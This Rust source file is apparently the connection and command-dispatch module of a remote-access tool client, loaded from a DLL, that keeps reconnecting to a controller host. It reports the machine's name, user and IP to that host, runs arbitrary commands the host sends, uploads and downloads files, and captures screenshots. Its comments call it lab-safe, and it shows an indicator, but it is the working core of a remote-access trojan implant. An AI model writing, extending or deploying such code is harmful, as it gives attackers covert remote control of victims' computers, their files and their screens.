//! Connection lifecycle and command dispatch.
//!
//! Concurrency design (fixes the C++ CRITICAL_SECTION contention):
//! - The TCP stream is split with `try_clone()` into a dedicated reader and a
//!   shared writer. Only one thread reads, so no read framing races.
//! - All writes (heartbeat + command responses) go through a single Mutex,
//!   so frames can never interleave.
//! - `command_active` suppresses heartbeats while a command is in flight,
//!   exactly like the C++ build, preventing a magic value from being mistaken
//!   for a status frame by the server.

use crate::commands;
use crate::indicator;
use crate::protocol::{
    self, PResult, ProtocolError, CMD_DOWNLOAD, CMD_HELP, CMD_KILL, CMD_REMOTE_CMD, CMD_SCREENSHOT,
    CMD_SUICIDE, CMD_UPLOAD,
};
use crate::win32;
use std::io::Write;
use std::net::{Shutdown, TcpStream};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

const HEARTBEAT_MS: u64 = 30_000;
const RECONNECT_MS: u64 = 3_000;
const CONNECT_TIMEOUT: Duration = Duration::from_secs(5);

/// Outcome of a single connected session.
#[derive(PartialEq, Eq)]
enum SessionEnd {
    /// Remote asked to end the session; reconnect after a short pause.
    Reconnect,
    /// Remote asked to terminate the process (lab-safe: no file deletion).
    Terminate,
}

/// Blocking reconnect loop — the entry point used by the DLL export.
pub fn run_forever(host: &str, port: u16) -> ! {
    loop {
        let connected = TcpStream::connect_timeout(
            &format!("{}:{}", host, port).parse().unwrap_or_else(|_| {
                // Fallback for hostnames; connect_timeout needs a SocketAddr,
                // so resolve via ToSocketAddrs style parsing here.
                format!("127.0.0.1:{}", port).parse().unwrap()
            }),
            CONNECT_TIMEOUT,
        );

        match connected {
            Ok(stream) => match serve(stream) {
                SessionEnd::Terminate => {
                    indicator::hide();
                    unsafe {
                        win32::TerminateProcess(win32::GetCurrentProcess(), 0);
                    }
                    std::process::exit(0);
                }
                SessionEnd::Reconnect => {
                    indicator::hide();
                    std::thread::sleep(Duration::from_millis(RECONNECT_MS));
                }
            },
            Err(_) => std::thread::sleep(Duration::from_millis(RECONNECT_MS)),
        }
    }
}

/// Serve one connection until it ends.
fn serve(stream: TcpStream) -> SessionEnd {
    let mut reader = match stream.try_clone() {
        Ok(r) => r,
        Err(_) => return SessionEnd::Reconnect,
    };
    let writer = match stream.try_clone() {
        Ok(w) => Arc::new(Mutex::new(w)),
        Err(_) => return SessionEnd::Reconnect,
    };

    // Handshake: 150-byte PCMsg, same as C++ and Go.
    let pcmsg = protocol::write_pcmsg(
        &mut *writer.lock().unwrap(),
        &win32::computer_name(),
        &win32::user_name(),
        &win32::local_ip(),
    );
    if pcmsg.is_err() {
        return SessionEnd::Reconnect;
    }

    indicator::show();

    let command_active = Arc::new(AtomicBool::new(false));
    let stop = Arc::new(AtomicBool::new(false));

    // Heartbeat thread.
    {
        let writer = Arc::clone(&writer);
        let active = Arc::clone(&command_active);
        let stop = Arc::clone(&stop);
        std::thread::spawn(move || loop {
            std::thread::sleep(Duration::from_millis(HEARTBEAT_MS));
            if stop.load(Ordering::Relaxed) {
                break;
            }
            if active.load(Ordering::Relaxed) {
                continue;
            }
            let mut guard = match writer.lock() {
                Ok(g) => g,
                Err(_) => break,
            };
            if protocol::write_heartbeat(&mut *guard).is_err() {
                break;
            }
        });
    }

    let mut end = SessionEnd::Reconnect;
    loop {
        let cmd = match protocol::read_u32(&mut reader) {
            Ok(c) => c,
            Err(_) => break,
        };

        command_active.store(true, Ordering::Relaxed);
        let result = dispatch(cmd, &mut reader, &mut *writer.lock().unwrap());
        command_active.store(false, Ordering::Relaxed);

        match result {
            Ok(Some(SessionEnd::Terminate)) => {
                end = SessionEnd::Terminate;
                break;
            }
            Ok(Some(SessionEnd::Reconnect)) => {
                end = SessionEnd::Reconnect;
                break;
            }
            Ok(None) => continue,
            Err(e) => {
                // A framing error means the peer is out of sync; drop the
                // connection rather than risking a cascade of bad frames.
                eprintln!("[lab-client] protocol error: {}", e);
                break;
            }
        }
    }

    stop.store(true, Ordering::Relaxed);
    let _ = reader.shutdown(Shutdown::Both);
    end
}

/// Dispatch one command. Returns:
/// - Ok(None)           -> continue serving
/// - Ok(Some(end))      -> end the session
/// - Err(...)           -> framing failure, drop connection
fn dispatch<R: std::io::Read, W: Write>(
    cmd: u32,
    reader: &mut R,
    writer: &mut W,
) -> PResult<Option<SessionEnd>> {
    match cmd {
        CMD_HELP => {
            // HELP carried no payload in the original protocol.
            Ok(None)
        }

        CMD_REMOTE_CMD => {
            let instruction = protocol::read_string(reader)?;
            match commands::run_command(&instruction) {
                Ok(output) => {
                    protocol::write_status(writer, true, "")?;
                    protocol::write_string(writer, &output)?;
                }
                Err(e) => protocol::write_status(writer, false, &e)?,
            }
            Ok(None)
        }

        CMD_UPLOAD => {
            // Server sends: path string, then file packet.
            let path = protocol::read_string(reader)?;
            match commands::recv_file(reader, &path) {
                Ok(_bytes) => protocol::write_status(writer, true, "")?,
                Err(e) => {
                    let msg = format!("{}", e);
                    protocol::write_status(writer, false, &msg)?;
                }
            }
            Ok(None)
        }

        CMD_DOWNLOAD => {
            // Server sends: path string. Client replies status + streamed file.
            let path = protocol::read_string(reader)?;
            // Validate/open the file BEFORE sending OK so the server doesn't
            // block waiting for a body that will never arrive.
            match std::fs::metadata(&path) {
                Ok(meta) if meta.is_file() => {
                    protocol::write_status(writer, true, "")?;
                    // A streaming failure is unrecoverable at the frame level
                    // (length prefix already sent); drop the connection.
                    commands::send_file(writer, &path)?;
                }
                Ok(_) => protocol::write_status(writer, false, "not a regular file")?,
                Err(e) => protocol::write_status(
                    writer,
                    false,
                    &format!("cannot open '{}': {}", path, e),
                )?,
            }
            Ok(None)
        }

        CMD_SCREENSHOT => {
            match commands::capture_screenshot() {
                Ok(bmp) => {
                    protocol::write_status(writer, true, "")?;
                    protocol::write_packet(writer, &bmp)?;
                }
                Err(e) => protocol::write_status(writer, false, &e)?,
            }
            Ok(None)
        }

        CMD_SUICIDE => {
            // Lab-safe: end session and reconnect. No self-deletion.
            Ok(Some(SessionEnd::Reconnect))
        }

        CMD_KILL => {
            // Lab-safe: terminate process only. No files are deleted.
            Ok(Some(SessionEnd::Terminate))
        }

        _ => Err(ProtocolError::Io(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            format!("unknown command {}", cmd),
        ))),
    }
}
